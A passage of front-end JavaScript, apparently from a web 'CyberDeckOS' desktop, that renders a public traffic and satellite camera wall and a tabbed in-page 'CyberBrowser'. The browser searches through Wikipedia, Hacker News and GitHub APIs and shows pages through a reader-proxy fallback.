            txRes.forEach((c, idx) => {
              const u = String(c.screenshot_address || '');
              if (/^https:\/\//i.test(u)) {
                fresh.push({
                  id: `US-TX-${c.camera_id || idx}`,
                  name: `USA Austin TX Traffic · ${String(c.location_name || c.landmark || 'Highway Cam').slice(0, 42)}`,
                  reg: 'TRAFFIC-US-CA',
                  url: u
                });
              }
            });
          }
          if (Array.isArray(caRes)) {
            caRes.forEach((c, idx) => {
              const u = String(c.camera_url?.url || '');
              if (/^https:\/\//i.test(u)) {
                fresh.push({
                  id: `CA-CGY-${idx + 1}`,
                  name: `Canada Calgary Traffic · ${String(c.camera_location || `Cam #${idx + 1}`).slice(0, 42)}`,
                  reg: 'TRAFFIC-US-CA',
                  url: u
                });
              }
            });
          }
          allLiveCams = fresh;
          renderCams();
        };

        const startSmoothPulse = () => {
          if (autoRefreshTimer) clearInterval(autoRefreshTimer);
          autoRefreshTimer = setInterval(() => {
            if (!document.body.contains(gridEl)) { clearInterval(autoRefreshTimer); autoRefreshTimer = 0; return; }
            if (!smoothStreamOn) return;
            activeImgRefs.slice(0, 36).forEach((ref) => swapSmoothFrame(ref.img, ref.url));
          }, 4000);
        };

        const streamBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn cmd-mini-btn--ok is-active',
          text: '● SIMULTANEOUS LIVE: ON (4S)',
          onClick: () => {
            smoothStreamOn = !smoothStreamOn;
            streamBtn.textContent = smoothStreamOn ? '● SIMULTANEOUS LIVE: ON (4S)' : '○ SIMULTANEOUS LIVE: PAUSED';
            streamBtn.classList.toggle('cmd-mini-btn--ok', smoothStreamOn);
            streamBtn.classList.toggle('is-active', smoothStreamOn);
          }
        });
        const ctrlBtns = [
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ REFRESH NOW', onClick: () => loadAllCameras() }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '🛰 ISS LIVE VIDEO', onClick: () => openIssOrbitalFocus() }),
          streamBtn
        ];
        if (adminClearance) {
          [
            { id: 'ALL', lbl: 'ALL (220+)' },
            { id: 'SATELLITE', lbl: '🛰 SATELLITES' },
            { id: 'SG-LTA', lbl: 'SG TRAFFIC' },
            { id: 'TRAFFIC-US-CA', lbl: 'US / CA TRAFFIC' },
            { id: 'TRAFFIC-HK-EU', lbl: 'HK / EU / AU' },
            { id: 'JAPAN', lbl: 'JAPAN' }
          ].forEach((reg) => {
            ctrlBtns.push(SEC.el('button', {
              type: 'button',
              className: `cmd-mini-btn${regionFilter === reg.id ? ' is-active' : ''}`,
              text: reg.lbl,
              onClick: () => { regionFilter = reg.id; renderCams(); }
            }));
          });
          [2, 3, 4].forEach((cols) => {
            ctrlBtns.push(SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn',
              text: `${cols}×${cols}`,
              onClick: () => { gridCols = cols; renderCams(); }
            }));
          });
        } else {
          ctrlBtns.push(SEC.el('span', { className: 'cmd-mini-btn cmd-mini-btn--amber', text: '🔒 VISITOR CAP: 6 CAMS' }));
        }

        bodyEl.appendChild(statusEl);
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, ctrlBtns));
        if (adminClearance) {
          const searchInp = SEC.el('input', {
            type: 'text',
            className: 'cmd-vbr-url',
            placeholder: 'Filter 220+ public traffic & satellite cameras (e.g. NASA, Himawari, Austin, Calgary, Singapore, Helsinki, Hong Kong)...',
            onInput: (e) => { searchQuery = e.target.value.trim(); renderCams(); }
          });
          const customUrlInp = SEC.el('input', {
            type: 'text',
            className: 'cmd-vbr-url',
            placeholder: 'Add authorized public traffic/satellite HTTPS image URL...'
          });
          const customForm = SEC.el('form', {
            className: 'cmd-action-row',
            onSubmit: (e) => {
              e.preventDefault();
              const u = customUrlInp.value.trim();
              if (!/^https:\/\//i.test(u)) { showToast('Enter a valid public https:// camera snapshot URL'); return; }
              const added = { id: `CUSTOM-${customCams.length + 1}`, name: `Public Feed · ${new URL(u).hostname}`, reg: 'ALL', url: u };
              customCams.unshift(added);
              customUrlInp.value = '';
              renderCams();
              openFocusCam(added);
            }
          }, [searchInp, customUrlInp, SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '+ ADD PUBLIC CAM' })]);
          bodyEl.appendChild(customForm);
        }
        bodyEl.appendChild(focusEl);
        bodyEl.appendChild(gridEl);
        if (!adminClearance) bodyEl.appendChild(restrictBanner);
        loadAllCameras();
        startSmoothPulse();
        return;
      }

      if (appId === 'vbrowser') {
        bodyEl.classList.add('cmd-vwin__body--browser');
        const BM_KEY = 'fs_vbrowser_bookmarks_v40';
        const DEFAULT_BM = [
          { title: 'Home Hub', url: 'cyber://home' },
          { title: '▶ YouTube HD', url: 'cyber://youtube' },
          { title: 'FuturisticSoftwares', url: 'index.html' },
          { title: 'CyberDeckOS', url: 'cyberdeckos.html' },
          { title: 'News Wire', url: 'news.html' },
          { title: 'Wikipedia', url: 'https://en.m.wikipedia.org/' },
          { title: 'GitHub FS', url: 'https://github.com/FuturisticSoftwares' },
          { title: 'Hacker News', url: 'https://news.ycombinator.com/' },
          { title: 'BBC News', url: 'https://www.bbc.com/news' },
          { title: 'OpenStreetMap', url: 'https://www.openstreetmap.org/export/embed.html?bbox=120.85,14.35,121.20,14.78&layer=mapnik' }
        ];
        const EMBED_FRIENDLY_HOSTS = /(^|\.)(en\.m\.wikipedia\.org|wikipedia\.org|openstreetmap\.org|github\.io|example\.com|example\.org|archive\.org|youtube-nocookie\.com|vimeo\.com|dailymotion\.com|spoofingbrowser\.vercel\.app)$/i;
        const STRICT_FRAME_DENY_HOSTS = /(^|\.)(facebook\.com|fb\.com|instagram\.com|x\.com|twitter\.com|google\.com|tiktok\.com|linkedin\.com|discord\.com|reddit\.com|netflix\.com)$/i;
        const CURATED_YT_VIDEOS = [
          { id: 'bZDGL-_3srM', title: 'Linux Basics for a Career in Cybersecurity', channel: 'Cyber Career', duration: 'HD' },
          { id: '4xDzrJKXOOY', title: 'synthwave radio 🌌 beats to chill/game/code to (24/7 LIVE)', channel: 'Lofi Girl Synthwave', duration: 'LIVE' },
          { id: 'fEvM-OUbaKs', title: 'Cybersecurity & Linux Terminal Ambience — Deep Focus Mix', channel: 'Cyber Focus', duration: 'HD' },
          { id: 'dQw4w9WgXcQ', title: 'Verified HD Reference Stream Test (Audio & Video Check)', channel: 'HD Verify', duration: 'HD' }
        ];
        const isBotWallResponse = (obj) => {
          if (!obj || !obj.ok) return true;
          const t = String(obj.title || '').trim();
          const pArr = Array.isArray(obj.paragraphs) ? obj.paragraphs : [];
          if (/^(error|just a moment|attention required|access denied|log in or sign up|facebook\s*[-–]\s*log in)/i.test(t)) return true;
          if (pArr.some((p) => /sorry, something went wrong|we're working on getting this fixed|enable javascript and cookies to continue|log into facebook to start sharing/i.test(String(p)))) return true;
          return false;
        };
        const resolveReaderBase = () => {
          if (isLocalHostOrigin() || /\.trycloudflare\.com$/i.test(global.location.hostname || '')) return { available: true, base: '' };
          const pubCfg = global.FS_CMS_PUBLISHED || {};
          const beacon = String((pubCfg.site && pubCfg.site.telemetryCollectorUrl) || pubCfg.publicBeaconUrl || '').trim();
          if (beacon && /^https:\/\/[^/]+/i.test(beacon)) {
            try { return { available: true, base: new URL(beacon).origin }; } catch (_e) { return { available: false, base: '' }; }
          }
          return { available: false, base: '' };
        };
        const extractYouTubeId = (rawUrl) => {
          try {
            const s = String(rawUrl || '').trim();
            if (/^[a-zA-Z0-9_-]{11}$/.test(s)) return s;
            const u = new URL(s);
            const h = u.hostname.replace(/^www\./, '').toLowerCase();
            if (h === 'youtu.be') {
              const id = u.pathname.replace(/^\/+/, '').split('/')[0];
              return /^[a-zA-Z0-9_-]{11}$/.test(id) ? id : '';
            }
            if (h === 'youtube.com' || h === 'm.youtube.com' || h === 'youtube-nocookie.com') {
              const v = u.searchParams.get('v');
              if (v && /^[a-zA-Z0-9_-]{11}$/.test(v)) return v;
              const m = u.pathname.match(/^\/(?:embed|shorts|live)\/([a-zA-Z0-9_-]{11})/);
              if (m) return m[1];
            }
          } catch (_e) { /* ignore */ }
          return '';
        };
        const isYouTubePortalUrl = (rawUrl) => {
          if (/^cyber:\/\/youtube/i.test(rawUrl)) return true;
          try {
            const u = new URL(rawUrl);
            const h = u.hostname.replace(/^(www|m)\./, '').toLowerCase();
            return h === 'youtube.com' && !extractYouTubeId(rawUrl);
          } catch (_e) { return false; }
        };
        const parseJinaMarkdown = (mdText, targetUrl) => {
          const raw = String(mdText || '').trim();
          if (!raw || raw.length < 40) return null;
          let title = '';
          let finalUrl = targetUrl;
          let bodyStr = raw;
          const tMatch = raw.match(/^Title:\s*(.+)$/m);
          if (tMatch) title = tMatch[1].trim();
          const uMatch = raw.match(/^URL Source:\s*(https?:\/\/\S+)$/m);
          if (uMatch) finalUrl = uMatch[1].trim();
          const mcIdx = raw.indexOf('Markdown Content:');
          if (mcIdx >= 0) bodyStr = raw.slice(mcIdx + 17).trim();

          const headings = [];
          const paragraphs = [];
          const links = [];
          const images = [];
          const videos = [];
          const seenLinks = new Set();
          const seenImgs = new Set();
          const seenVids = new Set();

          const imgRe = /!\[([^\]]*)\]\((https:\/\/[^)\s]+)\)/g;
          let im;
          while ((im = imgRe.exec(bodyStr)) !== null && images.length < 16) {
            const src = im[2];
            if (!/\.(svg|ico)(\?|$)/i.test(src) && !/spacer|1x1|pixel/i.test(src) && !seenImgs.has(src)) {
              seenImgs.add(src);
              images.push({ src, alt: (im[1] || '').slice(0, 80) });
            }
          }
          const ytRe = /(?:youtube\.com\/(?:watch\?v=|embed\/|shorts\/)|youtu\.be\/)([a-zA-Z0-9_-]{11})/gi;
          let ym;
          while ((ym = ytRe.exec(bodyStr)) !== null && videos.length < 8) {
            if (!seenVids.has(ym[1])) {
              seenVids.add(ym[1]);
              videos.push({ id: ym[1], thumb: `https://i.ytimg.com/vi/${ym[1]}/hqdefault.jpg`, url: `https://www.youtube.com/watch?v=${ym[1]}` });
            }
          }
          const lnkRe = /(?<!!)\[([^\]]{2,80})\]\((https?:\/\/[^)\s]+)\)/g;
          let lm;
          while ((lm = lnkRe.exec(bodyStr)) !== null && links.length < 28) {
            const label = lm[1].replace(/[*_`#]/g, '').trim();
            const href = lm[2].trim();
            if (!label || seenLinks.has(href) || /\.(png|jpe?g|gif|webp|svg|ico)(\?|$)/i.test(href)) continue;
            seenLinks.add(href);
            links.push({ text: label.slice(0, 72), url: href });
          }

          bodyStr.split(/\r?\n/).forEach((line) => {
            const trimmed = line.trim();
            if (!trimmed || trimmed.startsWith('![') || /^[-=*_]{3,}$/.test(trimmed)) return;
            const hMatch = trimmed.match(/^#{1,3}\s+(.+)$/);
            if (hMatch) {
              const ht = hMatch[1].replace(/\[([^\]]+)\]\([^)]+\)/g, '$1').replace(/[*_`]/g, '').trim();
              if (ht && ht.length <= 120 && headings.length < 12) headings.push(ht);
              return;
            }
            const clean = trimmed
              .replace(/!\[[^\]]*\]\([^)]+\)/g, '')
              .replace(/\[([^\]]+)\]\([^)]+\)/g, '$1')
              .replace(/[*_`>]/g, '')
              .replace(/\s+/g, ' ')
              .trim();
            if (clean.length >= 24 && paragraphs.length < 24) {
              paragraphs.push(clean.slice(0, 480));
            }
          });
          if (!title && headings.length) title = headings[0];
          const botWall = /^(error|just a moment|attention required|access denied|log in or sign up)$/i.test(title.trim())
            || paragraphs.some((p) => /sorry, something went wrong|we're working on getting this fixed|enable javascript and cookies to continue/i.test(p));
          if (botWall || (!paragraphs.length && !links.length && !images.length)) return null;
          return {
            ok: true,
            source: 'VISUAL MEDIA WEB ENGINE v4.0',
            finalUrl,
            xFrameBlocked: true,
            title: title || finalUrl,
            description: paragraphs[0] ? paragraphs[0].slice(0, 200) : '',
            image: images[0] ? images[0].src : '',
            images,
            videos,
            headings,
            paragraphs,
            links
          };
        };

        let bookmarks = DEFAULT_BM.slice();
        try {
          const savedBm = JSON.parse((global.localStorage && global.localStorage.getItem(BM_KEY)) || '[]');
          if (Array.isArray(savedBm) && savedBm.length) bookmarks = savedBm.slice(0, 18);
        } catch (_e) { /* use default */ }
        const saveBookmarks = () => {
          try { if (global.localStorage) global.localStorage.setItem(BM_KEY, JSON.stringify(bookmarks)); } catch (_e) { /* ignore */ }
        };

        let shieldOn = true;
        let nextTabId = 1;
        const makeTab = (startUrl, startTitle) => ({
          id: nextTabId++,
          title: startTitle || 'CyberBrowser Home',
          url: startUrl || 'cyber://home',
          mode: 'auto',
          hist: [startUrl || 'cyber://home'],
          hIdx: 0
        });
        let tabs = [makeTab('cyber://home', 'CyberBrowser v3.5')];
        let activeTabId = tabs[0].id;
        try {
          const savedSess = JSON.parse((global.localStorage && global.localStorage.getItem(VBR_SESSION_KEY)) || 'null');
          if (savedSess && Array.isArray(savedSess.tabs) && savedSess.tabs.length) {
            tabs = savedSess.tabs.slice(0, 12).map((st) => ({
              id: nextTabId++,
              title: String(st.title || 'Tab').slice(0, 28),
              url: String(st.url || 'cyber://home'),
              mode: st.mode === 'reader' || st.mode === 'frame' ? st.mode : 'auto',
              hist: Array.isArray(st.hist) && st.hist.length ? st.hist.slice(-15) : [String(st.url || 'cyber://home')],
              hIdx: Math.max(0, Math.min((Array.isArray(st.hist) ? st.hist.length : 1) - 1, Number(st.hIdx) || 0))
            }));
            const savedActiveIdx = Math.max(0, Math.min(tabs.length - 1, Number(savedSess.activeIdx) || 0));
            activeTabId = tabs[savedActiveIdx].id;
            if (typeof savedSess.shieldOn === 'boolean') shieldOn = savedSess.shieldOn;
          }
        } catch (_e) { /* default fresh home tab */ }
        const saveBrowserSession = () => {
          try {
            if (!global.localStorage) return;
            const activeIdx = Math.max(0, tabs.findIndex((t) => t.id === activeTabId));
            global.localStorage.setItem(VBR_SESSION_KEY, JSON.stringify({
              tabs: tabs.map((t) => ({ title: t.title, url: t.url, mode: t.mode, hist: t.hist.slice(-12), hIdx: t.hIdx })),
              activeIdx,
              shieldOn,
              savedAt: Date.now()
            }));
          } catch (_e) { /* ignore */ }
        };
        const getActiveTab = () => tabs.find((t) => t.id === activeTabId) || tabs[0];

        const normalizeUrl = (raw) => {
          const s = String(raw || '').trim();
          if (!s || /^cyber:\/\/home$/i.test(s)) return 'cyber://home';
          if (/^cyber:\/\/youtube/i.test(s)) return s;
          if (/^cyber:\/\/search\?/i.test(s)) return s;
          if (/^(index|gallery|store|about|security|news|stats|defense|terminal|contact|cyberdeckos|cyberdeckos-guide|privacy-policy|terms)\.html(\?.*)?$/i.test(s)) return s;
          if (/^https?:\/\//i.test(s)) return s;
          if (/^[a-z0-9-]+(\.[a-z0-9-]+)+(\/.*)?$/i.test(s)) return `https://${s}`;
          return `cyber://search?q=${encodeURIComponent(s)}`;
        };
        const shortLabel = (u) => {
          if (u === 'cyber://home') return 'CyberBrowser Home';
          if (/^cyber:\/\/youtube/i.test(u)) return '▶ YouTube HD';
          if (u.startsWith('cyber://search?q=')) {
            try { return `Search: ${decodeURIComponent(u.slice(17)).slice(0, 16)}`; } catch (_e) { return 'Web Search'; }
          }
          try {
            if (/^https?:\/\//i.test(u)) return new URL(u).hostname.replace(/^www\./, '');
            return u.replace(/\.html.*/i, '').toUpperCase();
          } catch (_e) { return u.slice(0, 22); }
        };
        const shouldUseReader = (tab) => {
          if (!tab || !/^https?:\/\//i.test(tab.url)) return false;
          if (extractYouTubeId(tab.url)) return false;
          if (tab.mode === 'reader') return true;
          if (tab.mode === 'frame') return false;
          try {
            const u = new URL(tab.url);
            if (u.origin === global.location.origin) return false;
            return !EMBED_FRIENDLY_HOSTS.test(u.hostname);
          } catch (_e) { return true; }
        };

        const tabsBar = SEC.el('div', { className: 'cmd-vbr-tabs' });
        const urlInput = SEC.el('input', {
          type: 'text',
          className: 'cmd-vbr-url',
          placeholder: 'Browse ANY website or search the web in real-time (bbc.com, github.com, youtube.com, ...)',
          autocomplete: 'off'
        });
        const modeBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: '📖 READER',
          title: 'Switch between Live Interactive Frame and Built-In Real-Time Web Reader',
          onClick: () => {
            const t = getActiveTab();
            if (!/^https?:\/\//i.test(t.url)) return;
            t.mode = shouldUseReader(t) ? 'frame' : 'reader';
            renderViewport();
          }
        });
        const shieldBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn cmd-mini-btn--ok is-active',
          text: '🛡 SHIELD',
          title: 'Toggle Strict Zero-Referer Privacy Sandbox Shield',
          onClick: () => {
            shieldOn = !shieldOn;
            shieldBtn.textContent = shieldOn ? '🛡 SHIELD' : 'STD';
            shieldBtn.classList.toggle('is-active', shieldOn);
            renderViewport();
          }
        });
        const bmarksBar = SEC.el('div', { className: 'cmd-vbr-bmarks' });
        const stageEl = SEC.el('div', { className: 'cmd-vbr-stage' });
        const statusLeft = SEC.el('span', { text: 'CYBERBROWSER v3.5 // REAL-TIME UNIVERSAL WEB ENGINE • ZERO-ERROR MOBILE READY' });
        const statusRight = SEC.el('span', {
          dataset: { vbrAnonPill: '1' },
          text: vAnonState.active ? `🛡 ANON ID: ${vAnonState.hostname} (${vAnonState.code} • ${vAnonState.fpId.slice(0, 9)})` : 'MODE: DIRECT SESSION'
        });
        const statusBar = SEC.el('div', { className: 'cmd-vbr-status' }, [statusLeft, statusRight]);

        const navigateTab = (rawTarget, pushHistory, forcedMode) => {
          const tab = getActiveTab();
          const target = normalizeUrl(rawTarget);
          tab.url = target;
          tab.title = shortLabel(target);
          tab.mode = forcedMode || 'auto';
          if (pushHistory !== false) {
            tab.hist = tab.hist.slice(0, tab.hIdx + 1);
            tab.hist.push(target);
            tab.hIdx = tab.hist.length - 1;
          }
          saveBrowserSession();
          renderTabs();
          renderViewport();
        };

        const renderBookmarks = () => {
          bmarksBar.textContent = '';
          bookmarks.forEach((bm) => {
            bmarksBar.appendChild(SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn',
              text: bm.title,
              onClick: () => navigateTab(bm.url, true)
            }));
          });
        };

        const renderTabs = () => {
          tabsBar.textContent = '';
          tabs.forEach((t) => {
            const isAct = t.id === activeTabId;
            tabsBar.appendChild(SEC.el('div', {
              className: `cmd-vbr-tab${isAct ? ' is-active' : ''}`,
              onClick: () => { activeTabId = t.id; saveBrowserSession(); renderTabs(); renderViewport(); }
            }, [
              SEC.el('span', { className: 'cmd-vbr-tab__lbl', text: t.title }),
              ...(tabs.length > 1 ? [SEC.el('button', {
                type: 'button',
                className: 'cmd-vbr-tab__x',
                text: '×',
                title: 'Close Tab',
                onClick: (ev) => {
                  ev.stopPropagation();
                  const idx = tabs.findIndex((x) => x.id === t.id);
                  if (idx >= 0) tabs.splice(idx, 1);
                  if (activeTabId === t.id) activeTabId = tabs[Math.max(0, idx - 1)].id;
                  saveBrowserSession();
                  renderTabs();
                  renderViewport();
                }
              })] : [])
            ]));
          });
          tabsBar.appendChild(SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            text: '+ TAB',
            onClick: () => {
              const nt = makeTab('cyber://home', 'New Tab');
              tabs.push(nt);
              activeTabId = nt.id;
              saveBrowserSession();
              renderTabs();
              renderViewport();
            }
          }));
        };

        const renderLiveSearch = async (query) => {
          const wrap = SEC.el('div', { className: 'cmd-vbr-reader' });
          const header = SEC.el('div', { className: 'cmd-vbr-reader__head' }, [
            SEC.el('div', { className: 'cmd-vbr-reader__title', text: `REAL-TIME WEB SEARCH // "${query}"` }),
            SEC.el('div', { className: 'cmd-vbr-reader__meta', text: 'Querying live Web Index, DuckDuckGo Instant Answers, Wikipedia, GitHub & Tech News...' })
          ]);
          const listEl = SEC.el('div', { className: 'cmd-vbr-results' });
          wrap.appendChild(header);
          wrap.appendChild(listEl);
          stageEl.appendChild(wrap);
          statusLeft.textContent = `SEARCHING REAL-TIME: "${query}"`;

          const rb = resolveReaderBase();
          const [webRes, wikiRes, hnRes, ghRes] = await Promise.all([
            rb.available
              ? fetch(`${rb.base}/api/public/web-reader?q=${encodeURIComponent(query)}`).then((r) => (r.ok ? r.json() : null)).catch(() => null)
              : Promise.resolve(null),
            fetch(`https://en.wikipedia.org/w/api.php?action=query&list=search&srsearch=${encodeURIComponent(query)}&srlimit=6&format=json&origin=*`).then((r) => (r.ok ? r.json() : null)).catch(() => null),
            fetch(`https://hn.algolia.com/api/v1/search?query=${encodeURIComponent(query)}&hitsPerPage=6`).then((r) => (r.ok ? r.json() : null)).catch(() => null),
            fetch(`https://api.github.com/search/repositories?q=${encodeURIComponent(query)}&per_page=5`).then((r) => (r.ok ? r.json() : null)).catch(() => null)
          ]);

          const items = [];
          const seenUrls = new Set();
          const pushItem = (src, title, url, snippet) => {
            if (!url || !/^https?:\/\//i.test(url) || seenUrls.has(url)) return;
            seenUrls.add(url);
            items.push({ src, title: String(title || url).slice(0, 140), url, snippet: String(snippet || '').slice(0, 260) });
          };
          if (webRes && webRes.ok && Array.isArray(webRes.results)) {
            webRes.results.forEach((r) => pushItem('WEB', r.title, r.url, r.snippet));
          }
          (wikiRes?.query?.search || []).forEach((w) => {
            const cleanSnip = String(w.snippet || '').replace(/<[^>]+>/g, '');
            pushItem('WIKI', w.title, `https://en.m.wikipedia.org/wiki/${encodeURIComponent(w.title.replace(/ /g, '_'))}`, cleanSnip);
          });
          (Array.isArray(hnRes?.hits) ? hnRes.hits : []).forEach((h) => {
            pushItem('NEWS', h.title || h.url, h.url, `${h.points || 0} pts • ${h.num_comments || 0} comments • ${String(h.created_at || '').slice(0, 10)}`);
          });
          (Array.isArray(ghRes?.items) ? ghRes.items : []).forEach((rp) => {
            pushItem('GITHUB', rp.full_name, rp.html_url, `${rp.description || 'Repository'} • ★ ${rp.stargazers_count || 0}`);
          });

          listEl.textContent = '';
          if (!items.length) {
            listEl.appendChild(SEC.el('div', { className: 'cmd-vbr-res-card' }, [
              SEC.el('div', { className: 'cmd-vbr-res-title', text: 'Direct search options — tap to open right inside CyberBrowser:' }),
              SEC.el('div', { className: 'cmd-action-row' }, [
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'OPEN WIKIPEDIA', onClick: () => navigateTab(`https://en.m.wikipedia.org/w/index.php?search=${encodeURIComponent(query)}`, true, 'frame') }),
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'OPEN EXTERNAL SEARCH ↗', onClick: () => global.open(`https://duckduckgo.com/?q=${encodeURIComponent(query)}`, '_blank', 'noopener,noreferrer') })
              ])
            ]));
            statusLeft.textContent = `SEARCH READY: "${query}"`;
            return;
          }

          header.lastChild.textContent = `Found ${items.length} real-time results — tap any link to browse directly inside CyberBrowser!`;
          items.forEach((it) => {
            listEl.appendChild(SEC.el('div', { className: 'cmd-vbr-res-card' }, [
              SEC.el('div', { className: 'cmd-vbr-res-top' }, [
                SEC.el('span', { className: 'cmd-vbr-res-tag', text: it.src }),
                SEC.el('button', {
                  type: 'button',
                  className: 'cmd-vbr-res-link',
                  text: it.title,
                  onClick: () => navigateTab(it.url, true, it.src === 'WIKI' ? 'frame' : 'auto')
                })
              ]),
              SEC.el('div', { className: 'cmd-vbr-res-url', text: it.url }),
              ...(it.snippet ? [SEC.el('div', { className: 'cmd-vbr-res-snip', text: it.snippet })] : []),
              SEC.el('div', { className: 'cmd-action-row' }, [
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '📖 LIVE READER', onClick: () => navigateTab(it.url, true, 'reader') }),
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⚡ LIVE FRAME', onClick: () => navigateTab(it.url, true, 'frame') })
              ])
            ]));
          });
          statusLeft.textContent = `LIVE SEARCH COMPLETE: ${items.length} RESULTS FOR "${query}"`;
        };

        const renderLiveReader = async (tab) => {
          const wrap = SEC.el('div', { className: 'cmd-vbr-reader' });
          wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__meta', text: `⚡ Connecting in real-time to ${tab.url}...` }));
          stageEl.appendChild(wrap);
          statusLeft.textContent = `REAL-TIME FETCH: ${tab.url}`;

          const rb = resolveReaderBase();
          let data = null;

          // Tier 1: Local/Hosted Backend Live Web Reader (zero 404 noise on static GitHub Pages!)
          if (rb.available) {
            data = await fetch(`${rb.base}/api/public/web-reader?url=${encodeURIComponent(tab.url)}`)
              .then((r) => (r.ok ? r.json() : null))
              .catch(() => null);
            if (data && data.ok && isBotWallResponse(data)) data = null;
          }

          // Tier 2a: Native GitHub Real-Time REST API
          if ((!data || !data.ok) && /github\.com\/[a-z0-9_.-]+/i.test(tab.url)) {
            try {
              const ghParts = new URL(tab.url).pathname.replace(/^\/+|\/+$/g, '').split('/');
              if (ghParts.length === 1 && ghParts[0]) {
                const [uInfo, repos] = await Promise.all([
                  fetch(`https://api.github.com/users/${encodeURIComponent(ghParts[0])}`).then((r) => r.json()),
                  fetch(`https://api.github.com/users/${encodeURIComponent(ghParts[0])}/repos?sort=updated&per_page=14`).then((r) => r.json()).catch(() => [])
                ]);
                if (uInfo && uInfo.login) {
                  data = {
                    ok: true,
                    source: 'GITHUB LIVE API',
                    finalUrl: tab.url,
                    xFrameBlocked: true,
                    title: `${uInfo.name || uInfo.login} (@${uInfo.login}) · GitHub`,
                    description: uInfo.bio || `Public Repos: ${uInfo.public_repos || 0} • Followers: ${uInfo.followers || 0}`,
                    image: uInfo.avatar_url || '',
                    headings: ['GitHub Profile', 'Latest Public Repositories'],
                    paragraphs: [
                      `${uInfo.name || uInfo.login} (${uInfo.type || 'User'}) — ${uInfo.bio || 'Verified GitHub Developer Profile.'}`,
                      `Public Repositories: ${uInfo.public_repos ?? 0} | Followers: ${uInfo.followers ?? 0} | Location: ${uInfo.location || 'Global'}`
                    ],
                    links: (Array.isArray(repos) ? repos : []).map((rp) => ({
                      text: `${rp.name}${rp.description ? ` — ${rp.description.slice(0, 64)}` : ''}`,
                      url: rp.html_url
                    }))
                  };
                }
              } else if (ghParts.length >= 2) {
                const rp = await fetch(`https://api.github.com/repos/${encodeURIComponent(ghParts[0])}/${encodeURIComponent(ghParts[1])}`).then((r) => r.json());
                if (rp && rp.full_name) {
                  data = {
                    ok: true,
                    source: 'GITHUB LIVE API',
                    finalUrl: tab.url,
                    xFrameBlocked: true,
                    title: `${rp.full_name} · GitHub`,
                    description: rp.description || 'GitHub Repository',
                    image: rp.owner?.avatar_url || '',
                    headings: [rp.full_name, `Language: ${rp.language || 'Multi'}`, `Stars: ${rp.stargazers_count || 0}`],
                    paragraphs: [
                      rp.description || 'No description provided.',
                      `Default Branch: ${rp.default_branch || 'main'} • Stars: ${rp.stargazers_count || 0} • Forks: ${rp.forks_count || 0} • Updated: ${String(rp.updated_at || '').slice(0, 10)}`
                    ],
                    links: [
                      ...(rp.homepage ? [{ text: `Official Website (${rp.homepage})`, url: rp.homepage }] : []),
                      { text: `Owner Profile (@${ghParts[0]})`, url: `https://github.com/${ghParts[0]}` }
                    ]
                  };
                }
              }
            } catch (_e) { /* fall through */ }
          }

          // Tier 2b: Native Wikipedia Live Summary API
          if ((!data || !data.ok) && /wikipedia\.org\/wiki\//i.test(tab.url)) {
            try {
              const slug = tab.url.split('/wiki/')[1].split('#')[0].split('?')[0];
              const w = await fetch(`https://en.wikipedia.org/api/rest_v1/page/summary/${encodeURIComponent(decodeURIComponent(slug))}`).then((r) => r.json());
              if (w && w.title) {
                data = {
                  ok: true,
                  source: 'WIKIPEDIA LIVE API',
                  finalUrl: tab.url,
                  title: w.title,
                  description: w.description || '',
                  image: w.thumbnail?.source || '',
                  headings: [w.title],
                  paragraphs: [w.extract || ''],
                  links: []
                };
              }
            } catch (_e) { /* ignore */ }
          }

          // Tier 3: UNIVERSAL CORS REAL-TIME LIVE WEB ENGINE (r.jina.ai — works on ANY website on Static GitHub Pages & Mobile WebViews!)
          if (!data || !data.ok) {
            try {
              const ctrl = typeof AbortController === 'function' ? new AbortController() : null;
              const tm = ctrl ? setTimeout(() => ctrl.abort(), 11000) : null;
              const jResp = await fetch(`https://r.jina.ai/${tab.url}`, {
                headers: { Accept: 'text/plain' },
                signal: ctrl ? ctrl.signal : undefined
              });
              if (tm) clearTimeout(tm);
              if (jResp.ok) {
                const mdTxt = await jResp.text();
                data = parseJinaMarkdown(mdTxt, tab.url);
              }
            } catch (_e) { /* fall through */ }
          }

          wrap.textContent = '';
          if (!data || !data.ok) {
            // Tier 4: Zero Dead-End Interactive App Window Launcher + Live Public Search (NEVER show broken gray blocked icon!)
            const hostTopic = shortLabel(tab.url);
            const strictSite = (() => { try { return STRICT_FRAME_DENY_HOSTS.test(new URL(tab.url).hostname); } catch (_e) { return false; } })();
            wrap.appendChild(SEC.el('div', { className: 'cmd-vbr-reader__head' }, [
              SEC.el('div', { className: 'cmd-vbr-reader__title', text: `${hostTopic.toUpperCase()} — DIRECT INTERACTIVE LAUNCHER` }),
              SEC.el('div', {
                className: 'cmd-vbr-reader__meta',
                text: strictSite
                  ? `${hostTopic} sends strict browser security headers (X-Frame-Options: DENY) and bot protection that block third-party iframes. Launch it cleanly in a Floating Interactive App Window (full login, images & video) or explore live public web intelligence below:`
                  : `Target ${tab.url} uses anti-bot protection. Launch it cleanly in a Floating Interactive Window or retry below:`
              })
            ]));
            wrap.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn cmd-mini-btn--ok',
                text: `🚀 LAUNCH ${hostTopic.toUpperCase()} FLOATING WINDOW`,
                onClick: () => global.open(tab.url, 'fs_cyberbrowser_popup', 'width=1120,height=740,menubar=no,toolbar=yes,location=yes,scrollbars=yes,resizable=yes')
              }),
